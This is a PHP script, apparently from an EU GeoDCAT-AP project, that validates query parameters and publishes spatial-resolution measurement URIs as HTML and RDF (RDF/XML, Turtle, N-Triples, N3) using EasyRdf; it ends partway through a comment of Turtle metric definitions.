<?php

ini_set('display_errors', 1);
ini_set('display_startup_errors', 1);
error_reporting(E_ALL);

require('./lib/composer/vendor/autoload.php');

function createPage($pageTitle = null, $pageSubTitle = null, $pageLogo = null, $css = array(), $cssCode = null, $js = array(), $jsCode = null, $head = null, $body = null, $footer = null, $lang = 'en') {
  $output = '<!DOCTYPE html><html lang="' . $lang . '"><head><meta charset="utf-8"/><title>' . strip_tags($pageTitle) . '</title>';
  foreach ($css as $v) {
    $output .= '<link rel="stylesheet" href="' . $v . '" type="text/css" />';
  }
  if ($cssCode != null) {
    $output .= '<style type="text/css">' . $cssCode . '</style>';
  }
  foreach ($js as $v) {
    $output .= '<script type="text/javascript" src="' . $v . '"></script>';
  }
  if ($jsCode != null) {
    $output .= '<script type="text/javascript">' . $jsCode . '</script>';
  }
  $output .= $head;
  $output .= '</head><body><header>';
  if ($pageLogo != '') {
    $output .= '<div class="logo">' . $pageLogo . '</div>';
  }
  $output .= '<h1>' . $pageTitle . '</h1>';
  if ($pageSubTitle != '') {
    $output .= '<p class="subtitle">' . $pageSubTitle . '</p>';
  }
  $output .= '</header><nav></nav><article>';
  $output .= $body;
  $output .= '<footer>' . $footer . '</footer>';
  $output .= '</article></body></html>';
  return $output;
}

$css[] = '/id/resolution/css/normalize.css';
$css[] = 'http://fonts.googleapis.com/css?family=Source+Sans+Pro:400,400italic,600,600italic,300';
$css[] = '/id/resolution/css/screen.css';
$js[] = 'http://code.jquery.com/jquery-1.11.0.min.js';

$pageTitle = "Measurement resolution";
$pageSubTitle = "HTTP URIs for measurement resolution";
$pageLogo = '<div class="logo"><a href="https://joinup.ec.europa.eu/node/139283/" target="_blank"><img src="/id/resolution/isa-dcat-ap-geo-logo.png" title="GeoDCAT-AP" width="90" height="90"/></a></div>';
$footer = '<footer><p>This work is jointly supported by the <a href="https://joinup.ec.europa.eu/community/are3na/" target="_blank">ARe3NA</a> and <a href="https://joinup.ec.europa.eu/community/semic/" target="_blank">SEMIC</a> Actions of the <a href="http://ec.europa.eu/isa/" target="_blank">EU ISA Programme</a>.</p><p> <a href="https://joinup.ec.europa.eu/community/are3na/" target="_blank"><img alt="ARe3NA" src="/id/resolution/isa-are3na-logo.jpg" height="70"></a>  <a href="https://joinup.ec.europa.eu/community/semic/" target="_blank"><img alt="SEMIC" src="http://geodcat-ap.semic.eu/common/isa-semic-logo.png" height="70"></a>  <a href="http://ec.europa.eu/isa/" target="_blank"><img alt="ISA" src="http://geodcat-ap.semic.eu/common/isa-logo.png" height="70"></a> </p></footer>';

$ns["dct"] = "http://purl.org/dc/terms/";
$ns["dqv"] = "http://www.w3.org/ns/dqv#";
$ns["geodcatap"] = "http://data.europa.eu/930/";
$ns["rdf"] = "http://www.w3.org/1999/02/22-rdf-syntax-ns#";
$ns["rdfs"] = "http://www.w3.org/2000/01/rdf-schema#";
$ns["sdmx-attribute"] = "http://purl.org/linked-data/sdmx/2009/attribute#";
//$ns["void"] = "http://rdfs.org/ns/void#";

//print_r($_GET);
//exit;

$types = array(
  "scale", 
//  "distance", 
  "horizontal-distance", 
  "vertical-distance", 
  "angular-distance"
);
$typesGroup = array(
  "scale" => "spatial", 
//  "distance" => "spatial", 
  "horizontal-distance" => "spatial", 
  "vertical-distance" => "spatial", 
  "angular-distance" => "spatial"
);
$typesLabel = array(
  "scale" => "scale", 
//  "distance" => "distance", 
  "horizontal-distance" => "horizontal ground distance", 
  "vertical-distance" => "vertical distance", 
  "angular-distance" => "angular distance"
);
$typesTitle = array(
  "scale" => "Spatial resolution as scale", 
//  "distance" => "Spatial resolution as distance", 
  "horizontal-distance" => "Spatial resolution as horizontal ground distance", 
  "vertical-distance" => "Spatial resolution as vertical distance", 
  "angular-distance" => "Spatial resolution as angular distance"
);
$typesDescription = array(
  "scale" => "Spatial resolution as scale", 
//  "distance" => "Spatial resolution as distance", 
  "horizontal-distance" => "Spatial resolution as horizontal ground distance", 
  "vertical-distance" => "Spatial resolution as vertical distance", 
  "angular-distance" => "Spatial resolution as angular distance"
);
$typesURI = array(
  "scale" => "http://data.europa.eu/930/SpatialResolutionAsScale", 
//  "distance" => "http://data.europa.eu/930/SpatialResolutionAsDistance", 
  "horizontal-distance" => "http://data.europa.eu/930/SpatialResolutionAsDistance", 
  "vertical-distance" => "http://data.europa.eu/930/SpatialResolutionAsVerticalDistance", 
  "angular-distance" => "http://data.europa.eu/930/SpatialResolutionAsAngularDistance"
);
$typesUoM = array(
  "scale" => 1, 
//  "distance" => "m", 
  "horizontal-distance" => "m", 
  "vertical-distance" => "m", 
  "angular-distance" => "deg"
);
$typesMin = array(
  "scale" => 1, 
//  "distance" => 0.000001, 
  "horizontal-distance" => 0.000001, 
  "vertical-distance" => 0.000001, 
  "angular-distance" => 0.000001
);
$typesMax = array(
  "scale" => null, 
//  "distance" => null, 
  "horizontal-distance" => null, 
  "vertical-distance" => null, 
  "angular-distance" => 360
);
$uoms = array(
  1,
  "m",
  "deg"
);
$uomsLabel = array(
  1 => "1",
  "m" => "metre(s)",
  "deg" => "decimal degree(s)"
);
$uomsURI = array(
  "m" => "http://www.wurvoc.org/vocabularies/om-1.8/metre",
  "deg" => "http://www.wurvoc.org/vocabularies/om-1.8/degree"
);
$formats = array(
  "html",
  "rdf",
  "nt",
  "n3",
  "ttl",
  "jsonld"
);
$formatsMT = array(
  "html" => "text/html",
  "rdf" => "application/xml",
  "nt" => "application/n-triples",
  "n3" => "text/n3",
  "ttl" => "text/turtle",
  "jsonld" => "application/ld+json",
);
$formatsMTLabel = array(
  "html" => "HTML",
  "rdf" => "RDF/XML",
  "nt" => "N-Triples",
  "n3" => "N3",
  "ttl" => "Turtle",
  "jsonld" => "JSON-LD",
);

$type = null;
$uom = null;
$quantity = null;
$format = "html";

$value = null;
$label = null;

if (isset($_GET["type"]) && in_array($_GET["type"], $types)) {
  $type = $_GET["type"];
}

if (isset($_GET["uom"]) && in_array($_GET["uom"], $uoms)) {
  $uom = $_GET["uom"];
}

if (isset($_GET["quantity"]) && is_numeric($_GET["quantity"])) {
  if ($typesMin[$type] === null || ($_GET["quantity"] >= $typesMin[$type])) {
    $quantity = $_GET["quantity"];
  }
}

if (isset($_GET["format"]) && in_array($_GET["format"], $formats)) {
  $format = $_GET["format"];
}

if ($type != '') {

  $uom = $typesUoM[$type];
/*  
  switch ($type) {
    case "scale":
      $uom = 1;
      break;
    case "distance":
      $uom = 'm';
      break;
    case "horizontal-distance":
      $uom = 'm';
      break;
    case "vertical-distance":
      $uom = 'm';
      break;
    case "angular-distance":
      $uom = 'deg';
      break;
  }
*/
  switch ($type) {
    case "scale":
      if (is_numeric($uom) && $uom > 0 && is_numeric($quantity) && $quantity >= 1) {
        $value = $uom / $quantity;
        $value = rtrim(number_format($uom / $quantity,24),0);
        $label = $uom . ':' . $quantity;
      }
      break;
    case "distance":
      if ($uom == 'm' && is_numeric($quantity) && $quantity > 0) {
        $value = $quantity;
        $label = $quantity . ' ' . $uomsLabel[$uom];
      }
      break;
    case "horizontal-distance":
      if ($uom == 'm' && is_numeric($quantity) && $quantity > 0) {
        $value = $quantity;
        $label = $quantity . ' ' . $uomsLabel[$uom];
      }
      break;
    case "vertical-distance":
      if ($uom == 'm' && is_numeric($quantity) && $quantity > 0) {
        $value = $quantity;
        $label = $quantity . ' ' . $uomsLabel[$uom];
      }
      break;
    case "angular-distance":
      if ($uom == 'deg' && is_numeric($quantity) && $quantity > 0) {
        $value = $quantity;
        $label = $quantity . ' ' . $uomsLabel[$uom];
      }
      break;
  }
}

if (trim($_GET["type"]) == '' && trim($_GET["quantity"]) == '') {

$uri = 'http://' . $_SERVER['SERVER_NAME'] . dirname($_SERVER['REQUEST_URI']) . '/' . basename($_SERVER['REQUEST_URI'], '.' . $format);
//$uri = null;

$voidns["dct"] = "http://purl.org/dc/terms/";
$voidns["foaf"] = "http://xmlns.com/foaf/0.1/";
$voidns["rdf"] = "http://www.w3.org/1999/02/22-rdf-syntax-ns#";
$voidns["void"] = "http://rdfs.org/ns/void#";

$namespaces = null;

foreach ($voidns as $k => $v) {
  $namespaces .= ' xmlns:' . $k . '="' . $v . '"';
}

  $output["rdf"]  = null;
  $output["rdf"] .= '<?xml version="1.0"  encoding="UTF-8"?>';
  $output["rdf"] .= '<rdf:RDF' . $namespaces . '>';
  $output["rdf"] .= '<void:DatasetDescription rdf:about="' . $uri . '/#about">';
  $output["rdf"] .= '<dct:modified rdf:datatype="http://www.w3.org/2001/XMLSchema#dateTime">' . date('c') . '</dct:modified>';
  $output["rdf"] .= '<foaf:primaryTopic rdf:resource="' . $uri . '/"/>';
  $output["rdf"] .= '</void:DatasetDescription>';
  $output["rdf"] .= '<void:Dataset rdf:about="' . $uri . '/">';
  $output["rdf"] .= '<dct:subject rdf:resource="http://inspire.ec.europa.eu/glossary/Resolution"/>';
  $output["rdf"] .= '<dct:title xml:lang="en">Measurement resolution</dct:title>';
  $output["rdf"] .= '<dct:description xml:lang="en">The dataset of all measurement resolutions.</dct:description>';
  $output["rdf"] .= '<void:uriSpace rdf:datatype="http://www.w3.org/2001/XMLSchema#anyURI">' . $uri . '/</void:uriSpace>';
  foreach ($ns as $n) {
    $output["rdf"] .= '<void:vocabulary rdf:resource="' . $n . '"/>';
  }
  foreach ($types as $t) {
//    $output["rdf"] .= '<void:classPartition rdf:resource="' . $typesURI[$t] . '"/>';
    $output["rdf"] .= '<void:exampleResource rdf:resource="' . $uri . '/' . $t . '/100"/>';
    $output["rdf"] .= '<void:subset>';
    $output["rdf"] .= '<void:Dataset rdf:about="' . $uri . '/' . $t . '/">';
//    $output["rdf"] .= '<dct:subject rdf:resource="http://dbpedia.org/resource/Location"/>';
    $output["rdf"] .= '<dct:title xml:lang="en">' . ucfirst($typesLabel[$t]) . '</dct:title>';
    $output["rdf"] .= '<dct:description xml:lang="en">The dataset of all ' . $typesLabel[$t] . 's.</dct:description>';
    $output["rdf"] .= '<void:uriSpace rdf:datatype="http://www.w3.org/2001/XMLSchema#anyURI">' . $uri . '/' . $t . '/</void:uriSpace>';
//    $output["rdf"] .= '<void:classPartition rdf:resource="' . $typesURI[$t] . '"/>';
    $output["rdf"] .= '<void:exampleResource rdf:resource="' . $uri . '/' . $t . '/100"/>';
    $output["rdf"] .= '</void:Dataset>';
    $output["rdf"] .= '</void:subset>';
  }
  $output["rdf"] .= '</void:Dataset>';
  $output["rdf"] .= '</rdf:RDF>';

  $graph = new EasyRdf_Graph;
  $graph->parse($output["rdf"], "rdfxml", $uri . '/');

  $output["nt"] = $graph->serialise("ntriples");
  $output["ttl"] = $graph->serialise("turtle");
  $output["n3"] = $graph->serialise("n3");
  $output["jsonld"] = 'disabled';
//  $output["jsonld"] = $graph->serialise("jsonld");
  
//  file_put_contents('.well-known/void.rdf', $output["rdf"]);
  file_put_contents('.well-known/void.ttl', $output["ttl"]);
  
$head  = null;
$head .= '<link href="' . $uri . '/" rel="canonical"/>';
$head .= '<link href="' . $uri . '/.well-known/void.ttl" rel="alternate" type="text/turtle" title="VoiD description"/>';
/*
foreach ($formats as $v) {
  if ($v == 'html') {
    $head .= '<link href="' . $uri . '.' . $v . '" rel="self" type="' . $formatsMT[$v] . '" title="' . $formatsMTLabel[$v] . '"/>';
  }
  else {
    $head .= '<link href="' . $uri . '.' . $v . '" rel="alternate" type="' . $formatsMT[$v] . '" title="' . $formatsMTLabel[$v] . '"/>';
  }
}
*/
$head .= '<script type="application/json+ld">' . $output["jsonld"] . '</script>';

$body = null;
$body .= '<section>';
$body .= '<h2>Types of measurement resolution</h2>';
$body .= '<ul>';
foreach($types as $t) {
  $body .= '<li><a href="' . $uri . '/' . $t . '/">' . ucfirst($typesLabel[$t]) . '</a></li>';
}
$body .= '</ul>';
$body .= '</section>';
$body .= '<section>';
$body .= '<h2>Properties</h2>';
$body .= '<table>';
$body .= '<tbody>';
$body .= '<tr>';
$body .= '<td>rdf:type</td>';
$body .= '<td><a href="' . $voidns["void"] . 'Dataset">void:Dataset</a></td>';
$body .= '</tr>';
$body .= '<tr>';
$body .= '<td>dct:subject</td>';
$body .= '<td><a href="http://inspire.ec.europa.eu/glossary/Resolution">http://inspire.ec.europa.eu/glossary/Resolution</a></td>';
$body .= '</tr>';
$body .= '<tr>';
$body .= '<td>dct:title</td>';
$body .= '<td>' . $pageTitle . '</td>';
$body .= '</tr>';
$body .= '<tr>';
$body .= '<td>dct:description</td>';
$body .= '<td>The dataset of all measurement resolutions.</td>';
$body .= '</tr>';
$body .= '<tr>';
$body .= '<td>void:uriSpace</td>';
$body .= '<td><a href="' . $uri . '/">' . $uri . '/</a></td>';
$body .= '</tr>';
foreach ($ns as $n) {
  $body .= '<tr>';
  $body .= '<td>void:vocabulary</td>';
  $body .= '<td><a href="' . $n . '/">' . $n . '</a></td>';
  $body .= '</tr>';
}
/*
foreach ($types as $t) {
  $body .= '<tr>';
  $body .= '<td>void:classPartition</td>';
  $body .= '<td><a href="' . $typesURI[$t] . '/">' . $typesURI[$t] . '/</a></td>';
  $body .= '</tr>';
} 
*/   
foreach ($types as $t) {
  $body .= '<tr>';
  $body .= '<td>void:exampleResource</td>';
  $body .= '<td><a href="' . $uri . '/' . $t . '/100">' . $uri . '/' . $t . '/100</a></td>';
  $body .= '</tr>';
}    
foreach ($types as $t) {
  $body .= '<tr>';
  $body .= '<td>void:subset</td>';
  $body .= '<td><a href="' . $uri . '/' . $t . '/">' . $uri . '/' . $t . '/</a></td>';
  $body .= '</tr>';
}    
$body .= '</tbody>';
$body .= '</table>';
$body .= '</section>';
  
$output["html"] = createPage($pageTitle, $pageSubTitle, $pageLogo, $css, $cssCode = null, $js, $jsCode = null, $head, $body, $footer);  

}
else {

if ($type != '' && trim($_GET["quantity"]) == '') {

$uri = 'http://' . $_SERVER['SERVER_NAME'] . dirname($_SERVER['REQUEST_URI']) . '/' . basename($_SERVER['REQUEST_URI'], '.' . $format);
//$uri = null;

$voidns["dct"] = "http://purl.org/dc/terms/";
$voidns["foaf"] = "http://xmlns.com/foaf/0.1/";
$voidns["rdf"] = "http://www.w3.org/1999/02/22-rdf-syntax-ns#";
$voidns["void"] = "http://rdfs.org/ns/void#";

$namespaces = null;

foreach ($voidns as $k => $v) {
  $namespaces .= ' xmlns:' . $k . '="' . $v . '"';
}

  $output["rdf"]  = null;
  $output["rdf"] .= '<?xml version="1.0"  encoding="UTF-8"?>';
  $output["rdf"] .= '<rdf:RDF' . $namespaces . '>';
  $output["rdf"] .= '<void:DatasetDescription rdf:about="' . $uri . '/#about">';
//  $output["rdf"] .= '<dct:modified rdf:datatype="http://www.w3.org/2001/XMLSchema#dateTime">' . date('c') . '</dct:modified>';
  $output["rdf"] .= '<foaf:primaryTopic rdf:resource="' . $uri . '/"/>';
  $output["rdf"] .= '</void:DatasetDescription>';
  $output["rdf"] .= '<void:Dataset rdf:about="' . $uri . '">';
  $output["rdf"] .= '<void:inDataset rdf:resource="' . dirname($uri) . '/"/>';
  $output["rdf"] .= '<dct:subject rdf:resource="http://dbpedia.org/resource/Location"/>';
  $output["rdf"] .= '<dct:title xml:lang="en">' . ucfirst($typesLabel[$type]) . '</dct:title>';
  $output["rdf"] .= '<dct:description xml:lang="en">The dataset of all ' . $typesLabel[$type] . 's.</dct:description>';
  $output["rdf"] .= '<void:uriSpace rdf:datatype="http://www.w3.org/2001/XMLSchema#anyURI">' . $uri . '</void:uriSpace>';
  foreach ($ns as $n) {
    $output["rdf"] .= '<void:vocabulary rdf:resource="' . $n . '"/>';
  }
  $output["rdf"] .= '</void:Dataset>';
  $output["rdf"] .= '</rdf:RDF>';

  $graph = new EasyRdf_Graph;
  $graph->parse($output["rdf"], "rdfxml", $uri . '/');

  $output["nt"] = $graph->serialise("ntriples");
  $output["ttl"] = $graph->serialise("turtle");
  $output["n3"] = $graph->serialise("n3");
  $output["jsonld"] = 'disabled';
//  $output["jsonld"] = $graph->serialise("jsonld");
  
$min = null;
$max = null;

if ($typesMin[$type] !== null) {
  $min = ' min="' . $typesMin[$type] . '"';
}
if ($typesMax[$type] !== null) {
  $max = ' max="' . $typesMax[$type] . '"';
}

$head  = null;
$head .= '<link href="' . $uri . '/" rel="canonical"/>';
//$head .= '<link href="' . $uri . '/.well-known/void.ttl" rel="alternate" type="text/turtle" title="VoiD description"/>';
/*
foreach ($formats as $v) {
  if ($v == 'html') {
    $head .= '<link href="' . $uri . '.' . $v . '" rel="self" type="' . $formatsMT[$v] . '" title="' . $formatsMTLabel[$v] . '"/>';
  }
  else {
    $head .= '<link href="' . $uri . '.' . $v . '" rel="alternate" type="' . $formatsMT[$v] . '" title="' . $formatsMTLabel[$v] . '"/>';
  }
}
*/
$head .= '<script type="application/json+ld">' . $output["jsonld"] . '</script>';

$body = null;
$body .= '<section>';
$body .= '<h2>' . ucfirst($typesLabel[$type]) . '</h2>';
$body .= '<form action="." method="get" onsubmit="window.location.href = $(this).attr(\'action\') + \'/\' + $(\'#quantity\').val();return false;">';
$body .= '<label for="quantity">' . ucfirst($uomsLabel[$uom]) . ':</label> ';
$body .= '<input required id="quantity" placeholder="e.g.: 100" type="number" step="any"' . $min . $max . '/> ';
$body .= '<input type="submit" value="Go"/> ';
$body .= '</form>';
$body .= '</section>';
$body .= '<section>';
$body .= '<h2>Properties</h2>';
$body .= '<table>';
$body .= '<tbody>';
$body .= '<tr>';
$body .= '<td>rdf:type</td>';
$body .= '<td><a href="' . $voidns["void"] . 'Dataset">void:Dataset</a></td>';
$body .= '</tr>';
$body .= '<tr>';
$body .= '<td>void:inDataset</td>';
$body .= '<td><a href="' . dirname($uri) . '/">' . dirname($uri) . '/</a></td>';
$body .= '</tr>';
/*
$body .= '<tr>';
$body .= '<td>dct:subject</td>';
$body .= '<td><a href="http://inspire.ec.europa.eu/glossary/Resolution">http://inspire.ec.europa.eu/glossary/Resolution</a></td>';
$body .= '</tr>';
*/
$body .= '<tr>';
$body .= '<td>dct:title</td>';
$body .= '<td>' . ucfirst($typesLabel[$type]) . '</td>';
$body .= '</tr>';
$body .= '<tr>';
$body .= '<td>dct:description</td>';
$body .= '<td>The dataset of all ' . $typesLabel[$type] . 's.</td>';
$body .= '</tr>';
$body .= '<tr>';
$body .= '<td>void:uriSpace</td>';
$body .= '<td><a href="' . $uri . '/">' . $uri . '/</a></td>';
$body .= '</tr>';
foreach ($ns as $n) {
  $body .= '<tr>';
  $body .= '<td>void:vocabulary</td>';
  $body .= '<td><a href="' . $n . '/">' . $n . '</a></td>';
  $body .= '</tr>';
}
/*
foreach ($types as $t) {
  $body .= '<tr>';
  $body .= '<td>void:classPartition</td>';
  $body .= '<td><a href="' . $typesURI[$t] . '/">' . $typesURI[$t] . '/</a></td>';
  $body .= '</tr>';
} 
*/   
$body .= '<tr>';
$body .= '<td>void:exampleResource</td>';
$body .= '<td><a href="' . $uri . '/100">' . $uri . '/100</a></td>';
$body .= '</tr>';
$body .= '</tbody>';
$body .= '</table>';
$body .= '</section>';
  
$output["html"] = createPage($pageTitle, $pageSubTitle, $pageLogo, $css, $cssCode = null, $js, $jsCode = null, $head, $body, $footer);  

}
else {

if ($type !== null && $uom !== null && $quantity !== null) {

$uri = 'http://' . $_SERVER['SERVER_NAME'] . dirname($_SERVER['REQUEST_URI']) . '/' . basename($_SERVER['REQUEST_URI'], '.' . $format);
//$uri = null;

$namespaces = null;

foreach ($ns as $k => $v) {
  $namespaces .= ' xmlns:' . $k . '="' . $v . '"';
}

$output["rdf"] = null;
$output["rdf"] .= '<?xml version="1.0"  encoding="UTF-8"?>';
$output["rdf"] .= '<rdf:RDF' . $namespaces . '>';
$output["rdf"] .= '<rdf:Description rdf:about="' . $uri . '">';
$output["rdf"] .= '<rdf:type rdf:resource="' . $ns["dqv"] . 'QualityMeasurement"/>';
$output["rdf"] .= '<rdfs:label xml:lang="en">Spatial resolution (' . $typesLabel[$type] . '): ' . $label . '</rdfs:label>';
$output["rdf"] .= '<dqv:isMeasurementOf rdf:resource="' . $typesURI[$type] . '"/>';
$output["rdf"] .= '<dqv:value rdf:datatype="http://www.w3.org/2001/XMLSchema#decimal">' . $value . '</dqv:value>';
if (isset($uomsURI[$uom])) {
  $output["rdf"] .= '<sdmx-attribute:unitMeasure rdf:resource="' . $uomsURI[$uom] . '"/>';
}
foreach ($formats as $f) {
  $output["rdf"] .= '<dct:hasFormat rdf:resource="' . $uri . '.' . $f . '"/>';
}
$output["rdf"] .= '</rdf:Description>';
$output["rdf"] .= '</rdf:RDF>';

  $graph = new EasyRdf_Graph;
  $graph->parse($output["rdf"], "rdfxml", $uri);
  
  $output["nt"] = $graph->serialise("ntriples");
  $output["ttl"] = $graph->serialise("turtle");
  $output["n3"] = $graph->serialise("n3");
  $output["jsonld"] = 'disabled';
//  $output["jsonld"] = $graph->serialise("jsonld");
  
/*
$output["html"] = null;
$output["html"] .= '<!DOCTYPE html>';
$output["html"] .= '<html lang="en">';
$output["html"] .= '<head>';
$output["html"] .= '<meta charset="utf-8"/>';
$output["html"] .= '<title>Spatial resolution (' . $typesLabel[$type] . '): ' . $label . '</title>';
$output["html"] .= '<link rel="stylesheet" type="text/css" href="http://geodcat-ap.semic.eu/common/normalize.css"/>';
$output["html"] .= '<link rel="stylesheet" type="text/css" href="http://fonts.googleapis.com/css?family=Source+Sans+Pro:400,400italic,600,600italic,300"/>';
$output["html"] .= '<link rel="stylesheet" type="text/css" href="http://geodcat-ap.semic.eu/common/screen.css"/>';
$output["html"] .= '<script type="text/javascript" src="http://code.jquery.com/jquery-1.11.0.min.js"></script>';
//$output["html"] .= '<link rel="stylesheet" type="text/css" href="http://geodcat-ap.semic.eu/geoiri/css/style.css"/>';
//$output["html"] .= '<script type="text/javascript" src="http://geodcat-ap.semic.eu/geoiri/js/script.js"></script>';
$output["html"] .= '<link href="' . $uri . '" rel="canonical"/>';
foreach ($formats as $v) {
  if ($v == 'html') {
    $output["html"] .= '<link href="' . $uri . '.' . $v . '" rel="self" type="' . $formatsMT[$v] . '" title="' . $formatsMTLabel[$v] . '"/>';
  }
  else {
    $output["html"] .= '<link href="' . $uri . '.' . $v . '" rel="alternate" type="' . $formatsMT[$v] . '" title="' . $formatsMTLabel[$v] . '"/>';
  }
}
$output["html"] .= '</head>';
$output["html"] .= '<body>';
$output["html"] .= '<header>';
$output["html"] .= '<div class="logo"><a href="https://joinup.ec.europa.eu/node/139283/" target="_blank"><img src="https://joinup.ec.europa.eu/sites/default/files/ckeditor_files/images/DCAT-AP-GEO.png" title="GeoDCAT-AP" width="90" height="90"/></a></div>';
$output["html"] .= '<h1>Measurement resolution</h1>';
$output["html"] .= '<p class="subtitle">HTTP URIs for measurement resolution</p>';
$output["html"] .= '</header>';
$output["html"] .= '<nav>';
$output["html"] .= '</nav>';
$output["html"] .= '<article>';
//$output["html"] .= '<h1>Spatial resolution (' . $typesLabel[$type] . '): ' . $label . '</h1>';
$output["html"] .= '<section>';
$output["html"] .= '<h2>' . ucfirst($typesLabel[$type]) . ': ' . $label . '</h2>';
$output["html"] .= '<dl>';
$output["html"] .= '<dt>URI</dt>';
$output["html"] .= '<dd><a href="' . $uri . '">' . $uri . '</a></dd>';
$output["html"] .= '<dt>Type</dt>';
$output["html"] .= '<dd><a href="' . $ns["dqv"] . 'QualityMeasurement">Quality Measurement</a></dd>';
//$output["html"] .= '<dt><code>dqv:isMeasurementOf</code></dt>';
//$output["html"] .= '<dd><code><a href="' . $typesURI[$type] . '">geodcatap:' . str_replace('http://data.europa.eu/930/', '', $typesURI[$type]) . '</a></code></dd>';
//$output["html"] .= '<dt><code>dqv:value</code></dt>';
//$output["html"] .= '<dd><code>' . $value . '</code></dd>';
if ($type != 'scale') {
//$output["html"] .= '<dt>code>sdmx-attribute:unitOfMeasure</code></dt>';
//$output["html"] .= '<dd><code><a href="' . $uomsURI[$uom] . '">om:' . str_replace('http://www.wurvoc.org/vocabularies/om-1.8/', '', $uomsURI[$uom]) . '</a></code></dd>';
}
$output["html"] .= '<dt>Raw data</dt>';
$output["html"] .= '<dd>';
  $output["html"] .= '<a href="' . $uri . '.rdf">RDF/XML</a>';
//foreach($formats as $f) {
//  $output["html"] .= '<a href="' . $uri . '.' . $f . '">' . $formatsMT[$f] . '</a> | ';
//}
$output["html"] .= '</dd>';
$output["html"] .= '</dl>';
$output["html"] .= '</section>';
$output["html"] .= '<section>';
$output["html"] .= '<h2>Properties</h2>';
$output["html"] .= '<table>';
$output["html"] .= '<tbody>';
$output["html"] .= '<tr>';
$output["html"] .= '<td>rdfs:label</td>';
$output["html"] .= '<td>Spatial resolution (' . $typesLabel[$type] . '): ' . $label . '</td>';
$output["html"] .= '</tr>';
$output["html"] .= '<tr>';
$output["html"] .= '<td>rdf:type</td>';
$output["html"] .= '<td><a href="' . $ns["dqv"] . 'QualityMeasurement">dqv:QualityMeasurement</a></td>';
$output["html"] .= '</tr>';
$output["html"] .= '<tr>';
$output["html"] .= '<td>dqv:isMeasurementOf</td>';
$output["html"] .= '<td><a href="' . $typesURI[$type] . '">geodcatap:' . str_replace('http://data.europa.eu/930/', '', $typesURI[$type]) . '</a></td>';
$output["html"] .= '</tr>';
$output["html"] .= '<tr>';
$output["html"] .= '<td>dqv:value</td>';
$output["html"] .= '<td>' . $value . '</td>';
$output["html"] .= '</tr>';
if ($type != 'scale') {
$output["html"] .= '<tr>';
$output["html"] .= '<td>sdmx-attribute:unitOfMeasure</td>';
$output["html"] .= '<td><a href="' . $uomsURI[$uom] . '">om:' . str_replace('http://www.wurvoc.org/vocabularies/om-1.8/', '', $uomsURI[$uom]) . '</a></td>';
$output["html"] .= '</tr>';
}
$output["html"] .= '</tbody>';
$output["html"] .= '</table>';
$output["html"] .= '</section>';
$output["html"] .= '<article>';
$output["html"] .= '<footer><p>This work is jointly supported by the <a href="https://joinup.ec.europa.eu/community/are3na/" target="_blank">ARe3NA</a> and <a href="https://joinup.ec.europa.eu/community/semic/" target="_blank">SEMIC</a> Actions of the <a href="http://ec.europa.eu/isa/" target="_blank">EU ISA Programme</a>.</p><p> <a href="https://joinup.ec.europa.eu/community/are3na/" target="_blank"><img alt="ARe3NA" src="https://joinup.ec.europa.eu/sites/default/files/imagecache/community_logo/22/2d/97/Are3na_small.png" width="70" height="70"></a>  <a href="https://joinup.ec.europa.eu/community/semic/" target="_blank"><img alt="SEMIC" src="https://joinup.ec.europa.eu/sites/default/files/imagecache/community_logo/cb/8f/68/SEMIC_Community_Logo.png" width="70" height="70"></a>  <a href="http://ec.europa.eu/isa/" target="_blank"><img alt="ISA" src="http://joinup.ec.europa.eu/sites/default/files/ckeditor_files/images/isa_logo.png" width="70" height="70"></a> </p></footer>';
$output["html"] .= '</body>';
$output["html"] .= '</html>';
*/

$head  = null;
$head .= '<link href="' . $uri . '" rel="canonical"/>';
foreach ($formats as $v) {
  if ($v == 'html') {
    $head .= '<link href="' . $uri . '.' . $v . '" rel="self" type="' . $formatsMT[$v] . '" title="' . $formatsMTLabel[$v] . '"/>';
  }
  else {
    $head .= '<link href="' . $uri . '.' . $v . '" rel="alternate" type="' . $formatsMT[$v] . '" title="' . $formatsMTLabel[$v] . '"/>';
  }
}
$head .= '<script type="application/json+ld">' . $output["jsonld"] . '</script>';

$body = null;
$body .= '<section>';
$body .= '<h2>' . ucfirst($typesLabel[$type]) . ': ' . $label . '</h2>';
$body .= '<dl>';
$body .= '<dt>URI</dt>';
$body .= '<dd><a href="' . $uri . '">' . $uri . '</a></dd>';
$body .= '<dt>Type</dt>';
$body .= '<dd><a href="' . $ns["dqv"] . 'QualityMeasurement">Quality Measurement</a></dd>';
$body .= '<dt>Raw data</dt>';
$body .= '<dd>';
foreach($formats as $f) {
  if ($f != 'html') {
    $body .= '<a href="' . $uri . '.' . $f . '">' . $formatsMTLabel[$f] . '</a> | ';
  }
}
$body .= '</dd>';
$body .= '</dl>';
$body .= '</section>';
$body .= '<section>';
$body .= '<h2>Properties</h2>';
$body .= '<table>';
$body .= '<tbody>';
$body .= '<tr>';
$body .= '<td>rdfs:label</td>';
$body .= '<td>Spatial resolution (' . $typesLabel[$type] . '): ' . $label . '</td>';
$body .= '</tr>';
$body .= '<tr>';
$body .= '<td>rdf:type</td>';
$body .= '<td><a href="' . $ns["dqv"] . 'QualityMeasurement">dqv:QualityMeasurement</a></td>';
$body .= '</tr>';
$body .= '<tr>';
$body .= '<td>dqv:isMeasurementOf</td>';
$body .= '<td><a href="' . $typesURI[$type] . '">geodcatap:' . str_replace('http://data.europa.eu/930/', '', $typesURI[$type]) . '</a></td>';
$body .= '</tr>';
$body .= '<tr>';
$body .= '<td>dqv:value</td>';
$body .= '<td>' . $value . '</td>';
$body .= '</tr>';
if ($type != 'scale') {
  $body .= '<tr>';
  $body .= '<td>sdmx-attribute:unitOfMeasure</td>';
  $body .= '<td><a href="' . $uomsURI[$uom] . '">om:' . str_replace('http://www.wurvoc.org/vocabularies/om-1.8/', '', $uomsURI[$uom]) . '</a></td>';
  $body .= '</tr>';
}
$body .= '</tbody>';
$body .= '</table>';
$body .= '</section>';


$output["html"] = createPage($pageTitle, $pageSubTitle, $pageLogo, $css, $cssCode = null, $js, $jsCode = null, $head, $body, $footer);



}}
/*

:spatialResolutionAsEquivalentScale a dqv:Metric;
    skos:definition "Spatial resolution of a dataset expressed as equivalent scale,
		    by using a representative fraction (e.g., 1:1,000, 1:1,000,000)."@en ;
    dqv:expectedDataType xsd:decimal ;
    dqv:inDimension dqv:precision 
    .
:spatialResolutionAsDistance  a  dqv:Metric;
    skos:definition "Spatial resolution of a dataset expressed as distance"@en ;
    dqv:expectedDataType xsd:decimal ;
    dqv:inDimension dqv:precision 
    .
    
:spatialResolutionAsAngularDistance a dqv:Metric;
     skos:definition "Spatial resolution of a dataset expressed as angular distance"@en ;
